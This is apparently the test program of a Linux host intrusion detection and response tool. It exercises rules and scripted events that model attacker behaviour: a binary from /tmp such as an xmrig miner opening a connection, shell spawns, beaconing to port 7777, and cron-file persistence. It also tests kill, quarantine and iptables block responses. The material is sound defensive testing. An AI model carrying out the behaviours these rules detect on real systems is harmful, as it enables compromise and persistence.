using System.Text.Json;
using Microsoft.Extensions.Options;
using Sherrif;
using Sherrif.Interfaces;
using Sherrif.Models;
using Sherrif.Services;

// Route service log output into a list instead of the console (also lets us assert on it).
var capturedLogs = new List<string>();
var logLock = new object();
Log.DefaultSink = line => { lock (logLock) { capturedLogs.Add(line); } };

bool LastLogContains(string fragment)
{
    lock (logLock)
    {
        for (var i = capturedLogs.Count - 1; i >= 0; i--)
        {
            if (capturedLogs[i].Contains(fragment, StringComparison.Ordinal)) return true;
        }
    }
    return false;
}

int CountLogsContaining(string fragment)
{
    lock (logLock)
    {
        var count = 0;
        foreach (var line in capturedLogs)
        {
            if (line.Contains(fragment, StringComparison.Ordinal)) count++;
        }
        return count;
    }
}

var failures = 0;

void Check(string name, bool condition)
{
    Console.WriteLine($"{(condition ? "PASS" : "FAIL")}  {name}");
    if (!condition) failures++;
}

// The JSONL alert sink (Phase 5) appends to options.AlertLogPath. On this
// (Windows) test host the default /var/log/sherrif/alerts.jsonl would resolve
// to an unwanted C:\var\... path, so every SherrifOptions instance in the
// Tester is pointed at a temp file instead. The dedicated sink check (Part K)
// uses its own temp path and asserts on the written JSON line.
var tempAlertLog = Path.Combine(Path.GetTempPath(), $"sherrif-tester-alerts-{Guid.NewGuid():N}.jsonl");

SherrifOptions TestOptions(Action<SherrifOptions>? mutate = null)
{
    var o = new SherrifOptions { AlertLogPath = tempAlertLog };
    mutate?.Invoke(o);
    return o;
}

// ---------------------------------------------------------------------------
// Part A: configuration — source-generated (trim-safe) deserialization.
// ---------------------------------------------------------------------------
var configPath = Path.Combine(AppContext.BaseDirectory, "sherrif.json");
SherrifOptions? options = null;
var deserialized = false;
try
{
    options = JsonSerializer.Deserialize(File.ReadAllText(configPath), SherrifJsonContext.Default.SherrifOptions);
    deserialized = options != null;
    // Point the JSONL sink at a temp file so the (Windows) test host never
    // writes to C:\var\log\sherrif\... (the shipped default).
    if (options != null) options.AlertLogPath = tempAlertLog;
}
catch (Exception ex)
{
    Console.WriteLine($"  (deserialization failed: {ex.Message})");
}

Check("sherrif.json deserializes via SherrifJsonContext", deserialized);
Check("pollIntervalMs > 0", options is { PollIntervalMs: > 0 });
Check("dryRun defaults to true in shipped config", options?.DryRun == true);
Check("at least one rule configured", options is { Rules.Count: > 0 });

var validationOk = true;
try
{
    options?.Validate();
}
catch (Exception ex)
{
    validationOk = false;
    Console.WriteLine($"  (validation failed: {ex.Message})");
}
Check("options.Validate() passes", validationOk);

// ---------------------------------------------------------------------------
// Part B: HostService boots and shuts down gracefully.
// ---------------------------------------------------------------------------
var service = new HostService(Options.Create(options ?? new SherrifOptions { AlertLogPath = tempAlertLog }));
var startCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var stopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));

var started = false;
try
{
    await service.StartAsync(startCts.Token);
    started = true;
}
catch (Exception ex)
{
    Console.WriteLine($"  (StartAsync threw: {ex.Message})");
}
Check("HostService.StartAsync completes", started);
Check("startup logged", LastLogContains("Starting up..."));

// Give the poll loop a moment to tick at least once.
await Task.Delay(600);

var stopped = false;
try
{
    await service.StopAsync(stopCts.Token);
    stopped = true;
}
catch (Exception ex)
{
    Console.WriteLine($"  (StopAsync threw: {ex.Message})");
}
Check("HostService.StopAsync completes", stopped);
Check("shutdown logged", LastLogContains("Stopping service..."));

// Phase 7: the fanotify realtime source probes at startup. On this (Windows)
// test host fanotify_init throws DllNotFoundException, so the source logs
// "polling only" and stays idle — the /proc poller remains the failsafe.
Check("fanotify: probe failed gracefully on non-Linux (polling only)", LastLogContains("polling only"));

service.Dispose();

// ---------------------------------------------------------------------------
// Part C: BehaviorEngine — pure matching, correlation, cooldown, allowlist.
// Each check gets a fresh engine so window/cooldown state never leaks between
// scenarios (the engine is the only stateful piece under test).
// ---------------------------------------------------------------------------

SherrifOptions EngineOptions() => new()
{
    PollIntervalMs = 250,
    DryRun = true,
    CooldownSeconds = 60,
    AlertLogPath = tempAlertLog,
    Rules = new List<BehaviorRule>
    {
        new()
        {
            Name = "tmp-dropper",
            Description = "Exec from /tmp that opens a network connection",
            Severity = Severity.Kill,
            Window = TimeSpan.FromSeconds(10),
            MinMatches = 2,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Process, Path = "^/tmp/" },
                new() { Type = EventType.Net }
            }
        },
        new()
        {
            Name = "shell-spawn",
            Severity = Severity.Alert,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 1,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Process, ProcessName = "^(sh|bash)$" }
            },
            IgnorePaths = new List<string> { "/usr/local/bin" }
        },
        new()
        {
            Name = "beacon",
            Severity = Severity.NetBlock,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 2,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Net, RemotePort = "7777" }
            }
        },
        new()
        {
            Name = "cron-child",
            Severity = Severity.Alert,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 1,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Process, ProcessName = "^bash$", ParentProcess = "^cron$" }
            }
        },
        new()
        {
            Name = "non-root-only",
            Severity = Severity.Alert,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 1,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Process, Uid = "1000" }
            }
        }
    }
};

var t0 = DateTime.UtcNow;

// C1: one condition satisfied is not enough — the Net half must also arrive.
// (The event's uid=1000 may legitimately fire the non-root-only rule; the
// assertion is that the tmp-dropper rule — which needs BOTH halves — does not.)
{
    var engine = new BehaviorEngine(EngineOptions());
    var none = engine.Process(new ProcessEvent(4242, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "/tmp/xmrig --donate", t0), t0);
    Check("dropper: process-from-/tmp alone does not fire", none.All(a => a.RuleName != "tmp-dropper"));

    var fired = engine.Process(new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", t0.AddSeconds(1)), t0.AddSeconds(1));
    Check("dropper: process + net within window fires", fired.Count == 1);
    Check("dropper: alert carries rule name + Kill severity",
        fired.Count == 1 && fired[0].RuleName == "tmp-dropper" && fired[0].Severity == Severity.Kill);
}

// C2: cooldown — the same target re-firing within CooldownSeconds is suppressed.
// (The uid=1000 events also fire the non-root-only rule; the assertions are
// scoped to the tmp-dropper rule, which is what the cooldown is being tested on.)
{
    var engine = new BehaviorEngine(EngineOptions());
    engine.Process(new ProcessEvent(4242, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "", t0), t0);
    var first = engine.Process(new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", t0.AddSeconds(1)), t0.AddSeconds(1));
    Check("cooldown: first burst fires", first.Any(a => a.RuleName == "tmp-dropper"));

    engine.Process(new ProcessEvent(4242, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "", t0.AddSeconds(2)), t0.AddSeconds(2));
    var second = engine.Process(new NetEvent(4242, "10.0.0.5:41001", "203.0.113.9", 7777, "SYN-SENT", t0.AddSeconds(3)), t0.AddSeconds(3));
    Check("cooldown: duplicate burst for same pid is suppressed", second.All(a => a.RuleName != "tmp-dropper"));

    // A different target is NOT on cooldown and still fires.
    engine.Process(new ProcessEvent(9999, 1, "init", "xmrig", "/tmp/xmrig2", "/tmp", 1000, "", t0.AddSeconds(4)), t0.AddSeconds(4));
    var other = engine.Process(new NetEvent(9999, "10.0.0.6:41000", "203.0.113.9", 7777, "SYN-SENT", t0.AddSeconds(5)), t0.AddSeconds(5));
    Check("cooldown: different pid still fires", other.Any(a => a.RuleName == "tmp-dropper"));
}

// C3: minMatches — one beacon hit is not enough, two within the window are.
{
    var engine = new BehaviorEngine(EngineOptions());
    var one = engine.Process(new NetEvent(111, "10.0.0.9:50000", "198.51.100.7", 7777, "SYN-SENT", t0), t0);
    Check("beacon: single hit does not fire (minMatches=2)", one.Count == 0);

    var two = engine.Process(new NetEvent(111, "10.0.0.9:50001", "198.51.100.7", 7777, "SYN-SENT", t0.AddSeconds(2)), t0.AddSeconds(2));
    Check("beacon: second hit within window fires", two.Count == 1 && two[0].RuleName == "beacon");
}

// C4: allowlist — a shell under an ignored path is invisible to the rule.
{
    var engine = new BehaviorEngine(EngineOptions());
    var ignored = engine.Process(new ProcessEvent(222, 1, "init", "bash", "/usr/local/bin/bash", "/root", 0, "bash -c id", t0), t0);
    Check("allowlist: shell under /usr/local/bin is ignored", ignored.Count == 0);

    var real = engine.Process(new ProcessEvent(223, 1, "init", "bash", "/bin/bash", "/root", 0, "bash -c id", t0.AddSeconds(1)), t0.AddSeconds(1));
    Check("allowlist: shell outside ignored paths fires", real.Count == 1 && real[0].RuleName == "shell-spawn");
}

// C5: parent-process correlation.
// (A "bash" event also legitimately fires shell-spawn and, with uid=1000,
// non-root-only; the assertions are scoped to the cron-child rule under test.)
{
    var engine = new BehaviorEngine(EngineOptions());
    var fromCron = engine.Process(new ProcessEvent(333, 44, "cron", "bash", "/bin/bash", "/tmp", 1000, "bash job.sh", t0), t0);
    Check("parent: bash spawned by cron fires", fromCron.Any(a => a.RuleName == "cron-child"));

    var fromSshd = new BehaviorEngine(EngineOptions())
        .Process(new ProcessEvent(334, 45, "sshd", "bash", "/bin/bash", "/home/u", 1000, "bash", t0), t0);
    Check("parent: bash spawned by sshd does not fire cron-child", fromSshd.All(a => a.RuleName != "cron-child"));
}

// C6: uid selector.
{
    var engine = new BehaviorEngine(EngineOptions());
    var root = engine.Process(new ProcessEvent(555, 1, "init", "probe", "/usr/bin/probe", "/", 0, "probe", t0), t0);
    Check("uid: root event does not match uid=1000 rule", root.Count == 0);

    var user = engine.Process(new ProcessEvent(556, 1, "init", "probe", "/usr/bin/probe", "/", 1000, "probe", t0.AddSeconds(1)), t0.AddSeconds(1));
    Check("uid: uid=1000 event fires", user.Count == 1 && user[0].RuleName == "non-root-only");
}

// C7: benign traffic matches nothing (the 'benign ssh session' scenario).
{
    var engine = new BehaviorEngine(EngineOptions());
    var benign = new List<Alert>();
    benign.AddRange(engine.Process(new ProcessEvent(666, 1, "init", "sshd", "/usr/sbin/sshd", "/", 0, "sshd: user@pts", t0), t0));
    benign.AddRange(engine.Process(new NetEvent(666, "10.0.0.1:22", "192.0.2.44", 22, "ESTABLISHED", t0.AddSeconds(1)), t0.AddSeconds(1)));
    Check("benign: sshd + port-22 session fires no rule", benign.Count == 0);
}

// C8: events outside the window do not correlate.
{
    var engine = new BehaviorEngine(EngineOptions());
    engine.Process(new ProcessEvent(777, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "", t0), t0);
    var late = engine.Process(new NetEvent(777, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", t0.AddSeconds(30)), t0.AddSeconds(30));
    Check("window: net event 30 s later (window=10 s) does not fire", late.Count == 0);
}

// C9 (Phase 7): IPidTracker — the shared PID claim mechanism that lets the
// /proc poller and the fanotify realtime source run side by side without
// double-firing. Pure C#, runs on any host.
{
    var tracker = new KnownPidTracker();
    Check("pid-tracker: first claim wins", tracker.TryMarkNew(1234));
    Check("pid-tracker: second claim for same pid loses", !tracker.TryMarkNew(1234));
    Check("pid-tracker: different pid still claimable", tracker.TryMarkNew(5678));
    tracker.Forget(1234);
    Check("pid-tracker: forgotten pid can be re-claimed", tracker.TryMarkNew(1234));
}

// ---------------------------------------------------------------------------
// Part D: ResponseService — dry-run gating and the kill path, with a fake
// killer standing in for libc kill(2). Drive the real service with fakes,
// assert on calls + captured logs.
// ---------------------------------------------------------------------------

var killer = new RecordingKiller();
var runner = new RecordingCommandRunner();
var dryResponse = new ResponseService(killer, runner, new SherrifOptions { DryRun = true, AlertLogPath = tempAlertLog });
var liveResponse = new ResponseService(killer, runner, new SherrifOptions { DryRun = false, AlertLogPath = tempAlertLog });

var dryResult = await dryResponse.KillAsync(4242);
Check("response: dry-run kill returns success", dryResult);
Check("response: dry-run does not call the killer", killer.Calls.Count == 0);
Check("response: dry-run is logged", LastLogContains("[dry-run] Would kill pid 4242"));

var liveResult = await liveResponse.KillAsync(4243);
Check("response: live kill returns success", liveResult);
Check("response: live kill calls the killer once for the right pid",
    killer.Calls.Count == 1 && killer.Calls[0].Pid == 4243);
Check("response: kill uses the 2 s SIGTERM grace period",
    killer.Calls.Count == 1 && killer.Calls[0].GracePeriod == TimeSpan.FromSeconds(2));

killer.FailNext = true;
var failedResult = await liveResponse.KillAsync(4244);
Check("response: killer failure is reported", !failedResult);
Check("response: killer failure is logged", LastLogContains("Kill of pid 4244 failed"));

var alert = new Alert("tmp-dropper", Severity.Kill, "desc", DateTime.UtcNow, "detail");
await liveResponse.AlertAsync(alert);
Check("response: alert is logged with rule name", LastLogContains("ALERT rule=tmp-dropper"));

// Quarantine — dry-run logs instead of executing (no mv/chmod attempted).
var qRunner = new RecordingCommandRunner();
var qDry = new ResponseService(killer, qRunner, new SherrifOptions { DryRun = true, QuarantineDir = "/var/lib/sherrif/quarantine", AlertLogPath = tempAlertLog });
var qDryResult = await qDry.QuarantineAsync("/etc/cron.d/evil");
Check("quarantine: dry-run returns success", qDryResult);
Check("quarantine: dry-run does not call the runner", qRunner.Invocations.Count == 0);
Check("quarantine: dry-run is logged", LastLogContains("[dry-run] Would quarantine /etc/cron.d/evil"));

// Quarantine — live path moves the file under quarantineDir/<timestamp>/ and chmod 000s it.
// (Path separators are normalized so the assertions hold on both Linux and Windows.)
var qLiveRunner = new RecordingCommandRunner();
var qLive = new ResponseService(killer, qLiveRunner, new SherrifOptions { DryRun = false, QuarantineDir = "/var/lib/sherrif/quarantine", AlertLogPath = tempAlertLog });
var qLiveResult = await qLive.QuarantineAsync("/etc/cron.d/evil");
Check("quarantine: live returns success", qLiveResult);
Check("quarantine: live runs mv then chmod (2 invocations)", qLiveRunner.Invocations.Count == 2);

string Norm(string p) => p.Replace('\\', '/');
Check("quarantine: mv moves the file into the quarantine dir",
    qLiveRunner.Invocations.Count >= 1 &&
    qLiveRunner.Invocations[0].FileName == "mv" &&
    qLiveRunner.Invocations[0].Args.Count == 2 &&
    Norm(qLiveRunner.Invocations[0].Args[0]) == "/etc/cron.d/evil" &&
    Norm(qLiveRunner.Invocations[0].Args[1]).StartsWith("/var/lib/sherrif/quarantine/") &&
    Norm(qLiveRunner.Invocations[0].Args[1]).EndsWith("/evil"));
Check("quarantine: chmod 000 is applied to the quarantined copy",
    qLiveRunner.Invocations.Count >= 2 &&
    qLiveRunner.Invocations[1].FileName == "chmod" &&
    qLiveRunner.Invocations[1].Args.Count == 2 &&
    qLiveRunner.Invocations[1].Args[0] == "000" &&
    Norm(qLiveRunner.Invocations[1].Args[1]).EndsWith("/evil"));

// ---------------------------------------------------------------------------
// Part E: HostService end-to-end — a scripted source drives the REAL engine +
// response pipeline (dry-run, so no syscall is attempted on this host).
// ---------------------------------------------------------------------------

var e2eOptions = new SherrifOptions
{
    PollIntervalMs = 250,
    DryRun = true,
    CooldownSeconds = 60,
    AlertLogPath = tempAlertLog,
    Rules = new List<BehaviorRule>
    {
        new()
        {
            Name = "tmp-dropper",
            Description = "Exec from /tmp that opens a network connection",
            Severity = Severity.Kill,
            Window = TimeSpan.FromSeconds(10),
            MinMatches = 2,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Process, Path = "^/tmp/" },
                new() { Type = EventType.Net }
            }
        }
    }
};

var scripted = new ScriptedEventSource(
    gapMs: 50,
    new ProcessEvent(4242, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "/tmp/xmrig --donate", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow));

var e2eKiller = new RecordingKiller();
var e2eRunner = new RecordingCommandRunner();
var e2eService = new HostService(
    Options.Create(e2eOptions),
    sources: new IEventSource[] { scripted },
    response: new ResponseService(e2eKiller, e2eRunner, e2eOptions));

var e2eStartCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var e2eStopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
await e2eService.StartAsync(e2eStartCts.Token);

// Let the scripted events flow through engine → dispatch (detached task).
await Task.Delay(400);

Check("e2e: alert was raised through the pipeline", LastLogContains("ALERT rule=tmp-dropper"));
Check("e2e: dry-run kill was dispatched for the scripted pid", LastLogContains("[dry-run] Would kill pid 4242"));
Check("e2e: no real kill was attempted", e2eKiller.Calls.Count == 0);

await e2eService.StopAsync(e2eStopCts.Token);
e2eService.Dispose();

// Phase 7: the FanotifyProcessSource can be constructed and started/stopped
// without crashing. On this (Windows) test host the probe fails (DllNotFound
// Exception), so the source logs "polling only" and stays idle — the /proc
// poller remains the failsafe. This verifies the source's graceful-degradation
// path end-to-end.
{
    var fanotifyService = new FanotifyProcessService(e2eOptions, new KnownPidTracker());
    var fanotifyStartCts = new CancellationTokenSource(TimeSpan.FromSeconds(5));
    var fanotifyStopCts = new CancellationTokenSource(TimeSpan.FromSeconds(5));
    var fanotifyStarted = false;
    try
    {
        await fanotifyService.StartAsync(fanotifyStartCts.Token);
        fanotifyStarted = true;
    }
    catch (Exception ex)
    {
        Console.WriteLine($"  (FanotifyProcessSource.StartAsync threw: {ex.Message})");
    }
    Check("fanotify: source starts without crashing on non-Linux", fanotifyStarted);

    var fanotifyStopped = false;
    try
    {
        await fanotifyService.StopAsync(fanotifyStopCts.Token);
        fanotifyStopped = true;
    }
    catch (Exception ex)
    {
        Console.WriteLine($"  (FanotifyProcessSource.StopAsync threw: {ex.Message})");
    }
    Check("fanotify: source stops without crashing on non-Linux", fanotifyStopped);
}

// ---------------------------------------------------------------------------
// Part F: scenario 2 — cron write → Quarantine. A scripted FileEvent (a cron
// file being created) drives the REAL engine + response pipeline. The rule
// fires with severity Quarantine; the response moves the file under the
// quarantine dir and chmod 000s it. A fake runner records the mv/chmod so no
// real file is touched on this host.
// ---------------------------------------------------------------------------

var s2Options = new SherrifOptions
{
    PollIntervalMs = 250,
    DryRun = false, // dispatch for real (through the fake runner)
    CooldownSeconds = 60,
    QuarantineDir = "/var/lib/sherrif/quarantine",
    AlertLogPath = tempAlertLog,
    Rules = new List<BehaviorRule>
    {
        new()
        {
            Name = "cron-persistence",
            Description = "A cron file created or modified is a persistence attempt.",
            Severity = Severity.Quarantine,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 1,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.File, Path = "^/etc/cron" }
            }
        }
    }
};

var s2Source = new ScriptedEventSource(
    gapMs: 50,
    new FileEvent("/etc/cron.d/evil", "CREATE", null, 0));

var s2Killer = new RecordingKiller();
var s2Runner = new RecordingCommandRunner();
var s2Service = new HostService(
    Options.Create(s2Options),
    sources: new IEventSource[] { s2Source },
    response: new ResponseService(s2Killer, s2Runner, s2Options));

var s2StartCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var s2StopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
await s2Service.StartAsync(s2StartCts.Token);

// Let the scripted event flow through engine → dispatch (detached task).
await Task.Delay(400);

Check("scenario2: alert was raised through the pipeline", LastLogContains("ALERT rule=cron-persistence"));
Check("scenario2: quarantine was dispatched (mv recorded)",
    s2Runner.Invocations.Any(i => i.FileName == "mv" && i.Args.Count == 2 && i.Args[0] == "/etc/cron.d/evil"));
Check("scenario2: quarantined copy is chmod 000'd",
    s2Runner.Invocations.Any(i => i.FileName == "chmod" && i.Args.Count == 2 && i.Args[0] == "000"));
Check("scenario2: no kill was attempted", s2Killer.Calls.Count == 0);

await s2Service.StopAsync(s2StopCts.Token);
s2Service.Dispose();

// ---------------------------------------------------------------------------
// Part G: scenario 3 — beacon → NetBlock. A scripted burst of SYN-SENT
// connections to a non-standard port drives the REAL engine + response
// pipeline. The rule fires with severity NetBlock; the response inserts an
// iptables DROP rule. A fake runner records the exact iptables invocation so
// no real firewall is touched on this host.
// ---------------------------------------------------------------------------

SherrifOptions BeaconOptions(bool dryRun) => new()
{
    PollIntervalMs = 250,
    DryRun = dryRun,
    CooldownSeconds = 60,
    AlertLogPath = tempAlertLog,
    Rules = new List<BehaviorRule>
    {
        new()
        {
            Name = "beacon",
            Description = "Repeated outbound connections to a non-standard port.",
            Severity = Severity.NetBlock,
            Window = TimeSpan.FromSeconds(30),
            MinMatches = 2,
            Conditions = new List<Condition>
            {
                new() { Type = EventType.Net, RemotePort = "7777" }
            }
        }
    }
};

var s3Options = BeaconOptions(dryRun: false);
var s3Source = new ScriptedEventSource(
    gapMs: 50,
    new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41001", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow));

var s3Killer = new RecordingKiller();
var s3Runner = new RecordingCommandRunner();
var s3Service = new HostService(
    Options.Create(s3Options),
    sources: new IEventSource[] { s3Source },
    response: new ResponseService(s3Killer, s3Runner, s3Options));

var s3StartCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var s3StopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
await s3Service.StartAsync(s3StartCts.Token);

// Let the scripted events flow through engine → dispatch (detached task).
await Task.Delay(400);

Check("scenario3: alert was raised through the pipeline", LastLogContains("ALERT rule=beacon"));
Check("scenario3: netblock was dispatched (iptables -I OUTPUT recorded)",
    s3Runner.Invocations.Any(i => i.FileName == "iptables" &&
        i.Args.Count == 10 &&
        i.Args[0] == "-I" && i.Args[1] == "OUTPUT" &&
        i.Args[2] == "-d" && i.Args[3] == "203.0.113.9" &&
        i.Args[4] == "-m" && i.Args[5] == "comment" &&
        i.Args[6] == "--comment" && i.Args[7] == "sherrif:203.0.113.9" &&
        i.Args[8] == "-j" && i.Args[9] == "DROP"));
Check("scenario3: no kill was attempted", s3Killer.Calls.Count == 0);

await s3Service.StopAsync(s3StopCts.Token);
s3Service.Dispose();

// Scenario 3, dry-run variant: the alert is logged, the action is logged
// instead of executed, and the runner is never called.
var s3DryOptions = BeaconOptions(dryRun: true);
var s3DrySource = new ScriptedEventSource(
    gapMs: 50,
    new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41001", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow));

var s3DryKiller = new RecordingKiller();
var s3DryRunner = new RecordingCommandRunner();
var s3DryService = new HostService(
    Options.Create(s3DryOptions),
    sources: new IEventSource[] { s3DrySource },
    response: new ResponseService(s3DryKiller, s3DryRunner, s3DryOptions));

var s3DryStartCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var s3DryStopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
await s3DryService.StartAsync(s3DryStartCts.Token);

await Task.Delay(400);

Check("scenario3-dry: alert was raised through the pipeline", LastLogContains("ALERT rule=beacon"));
Check("scenario3-dry: netblock was logged instead of executed", LastLogContains("[dry-run] Would netblock 203.0.113.9"));
Check("scenario3-dry: no iptables invocation was made", s3DryRunner.Invocations.Count == 0);
Check("scenario3-dry: no kill was attempted", s3DryKiller.Calls.Count == 0);

await s3DryService.StopAsync(s3DryStopCts.Token);
s3DryService.Dispose();

// ---------------------------------------------------------------------------
// Part H: scenario 4 — cooldown end-to-end. Two identical beacon bursts for
// the same remote endpoint within the cooldown window: the first fires and
// is netblocked, the second is suppressed (no second alert, no second
// iptables insert).
// ---------------------------------------------------------------------------

var s4Options = BeaconOptions(dryRun: false);
var s4Source = new ScriptedEventSource(
    gapMs: 50,
    new NetEvent(4242, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41001", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41002", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow),
    new NetEvent(4242, "10.0.0.5:41003", "203.0.113.9", 7777, "SYN-SENT", DateTime.UtcNow));

var s4Killer = new RecordingKiller();
var s4Runner = new RecordingCommandRunner();
var s4Service = new HostService(
    Options.Create(s4Options),
    sources: new IEventSource[] { s4Source },
    response: new ResponseService(s4Killer, s4Runner, s4Options));

var s4StartCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var s4StopCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
var s4AlertsBefore = CountLogsContaining("ALERT rule=beacon"); // Part G already logged some
await s4Service.StartAsync(s4StartCts.Token);

await Task.Delay(400);

Check("scenario4: first burst fired exactly once", CountLogsContaining("ALERT rule=beacon") == s4AlertsBefore + 1);
Check("scenario4: second burst within cooldown was suppressed (one iptables insert)",
    s4Runner.Invocations.Count(i => i.FileName == "iptables" && i.Args.Count > 0 && i.Args[0] == "-I") == 1);
Check("scenario4: no rule was removed", s4Runner.Invocations.All(i => i.Args.Count == 0 || i.Args[0] != "-D"));
Check("scenario4: no kill was attempted", s4Killer.Calls.Count == 0);

await s4Service.StopAsync(s4StopCts.Token);
s4Service.Dispose();

// ---------------------------------------------------------------------------
// Part I: IptablesService — direct checks of the jail/unjail/list state
// machine, driven by a runner that returns canned `iptables -S OUTPUT` output
// (so IsJailed/GetJailedIps see a consistent chain state across calls).
// ---------------------------------------------------------------------------

var iptRunner = new CannedCommandRunner();
var ipt = new IptablesService(iptRunner);

var jailOk = await ipt.JailAsync("203.0.113.9");
Check("iptables: JailAsync inserts a sherrif:-commented DROP rule",
    jailOk && iptRunner.Invocations.Any(i => i.FileName == "iptables" &&
        i.Args.Count == 10 &&
        i.Args[0] == "-I" && i.Args[1] == "OUTPUT" &&
        i.Args[2] == "-d" && i.Args[3] == "203.0.113.9" &&
        i.Args[4] == "-m" && i.Args[5] == "comment" &&
        i.Args[6] == "--comment" && i.Args[7] == "sherrif:203.0.113.9" &&
        i.Args[8] == "-j" && i.Args[9] == "DROP"));

// Simulate the chain now carrying the rule: a second JailAsync must be a no-op.
iptRunner.ListOutput = "iptables: Chain OUTPUT (policy ACCEPT)\n" +
    "-A OUTPUT -d 203.0.113.9/32 -m comment --comment sherrif:203.0.113.9 -j DROP\n";
Check("iptables: IsJailedAsync sees the sherrif: rule", await ipt.IsJailedAsync("203.0.113.9"));
var insertsBefore = iptRunner.Invocations.Count(i => i.Args.Count > 0 && i.Args[0] == "-I");
var alreadyJailed = await ipt.JailAsync("203.0.113.9");
Check("iptables: second JailAsync is a no-op (already jailed)",
    !alreadyJailed && iptRunner.Invocations.Count(i => i.Args.Count > 0 && i.Args[0] == "-I") == insertsBefore);

// Unjail removes the rule (looping while the canned chain still shows it).
var unjailOk = await ipt.UnjailAsync("203.0.113.9");
Check("iptables: UnjailAsync removes the sherrif: rule",
    unjailOk && iptRunner.Invocations.Any(i => i.FileName == "iptables" &&
        i.Args.Count == 10 &&
        i.Args[0] == "-D" && i.Args[1] == "OUTPUT" &&
        i.Args[2] == "-d" && i.Args[3] == "203.0.113.9" &&
        i.Args[4] == "-m" && i.Args[5] == "comment" &&
        i.Args[6] == "--comment" && i.Args[7] == "sherrif:203.0.113.9" &&
        i.Args[8] == "-j" && i.Args[9] == "DROP"));

// GetJailedIps parses both v4 and v6 chains and ignores foreign rules.
iptRunner.ListOutput = "iptables: Chain OUTPUT (policy ACCEPT)\n" +
    "-A OUTPUT -d 198.51.100.7/32 -m comment --comment sherrif:198.51.100.7 -j DROP\n" +
    "-A OUTPUT -d 192.0.2.10/32 -m comment --comment other-tool -j DROP\n";
iptRunner.ListOutput6 = "ip6tables: Chain OUTPUT (policy ACCEPT)\n" +
    "-A OUTPUT -d 2001:db8::5/128 -m comment --comment sherrif:2001:db8::5 -j DROP\n";
var jailed = await ipt.GetJailedIpsAsync();
Check("iptables: GetJailedIpsAsync lists sherrif: rules from v4 + v6 chains",
    jailed.Count == 2 && jailed.Contains("198.51.100.7") && jailed.Contains("2001:db8::5"));
Check("iptables: foreign (non-sherrif) rules are ignored", !jailed.Contains("192.0.2.10"));

// IPv6 addresses go through ip6tables.
var v6Runner = new CannedCommandRunner();
var v6Ipt = new IptablesService(v6Runner);
var v6Ok = await v6Ipt.JailAsync("2001:db8::5");
Check("iptables: IPv6 jail uses ip6tables",
    v6Ok && v6Runner.Invocations.Any(i => i.FileName == "ip6tables" &&
        i.Args.Count == 10 &&
        i.Args[0] == "-I" && i.Args[1] == "OUTPUT" &&
        i.Args[2] == "-d" && i.Args[3] == "2001:db8::5" &&
        i.Args[6] == "--comment" && i.Args[7] == "sherrif:2001:db8::5" &&
        i.Args[8] == "-j" && i.Args[9] == "DROP"));

// ---------------------------------------------------------------------------
// Part J: NetworkMonitorService — /proc/net/tcp{,6} line parsing (the same
// parser the poll loop uses; exercised via the test seam on this host).
// ---------------------------------------------------------------------------

var header = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode";
var v4Line = "   0: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1 0000000000000000 100 0 0 10 0";
var v4Conn = "   1: 0100007F:9C3E 090D000B:1E24 01 00000000:00000000 00:00000000 00000000  1000        0 67890 1 0000000000000000 20 4 28 10 -1";
var v6Line = "   2: 00000000000000000000000001000000:1F90 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11111 1 0000000000000000 100 0 0 10 0";
var v6Conn = "   3: 00000000000000000000000001000000:9C3E B80D0120000000000000000005000000:1E24 01 00000000:00000000 00:00000000 00000000  1000        0 22222 1 0000000000000000 20 4 28 10 -1";

Check("monitor: header line is skipped", NetworkMonitorService.ParseLine(header) is null);
Check("monitor: malformed line is skipped", NetworkMonitorService.ParseLine("garbage line") is null);

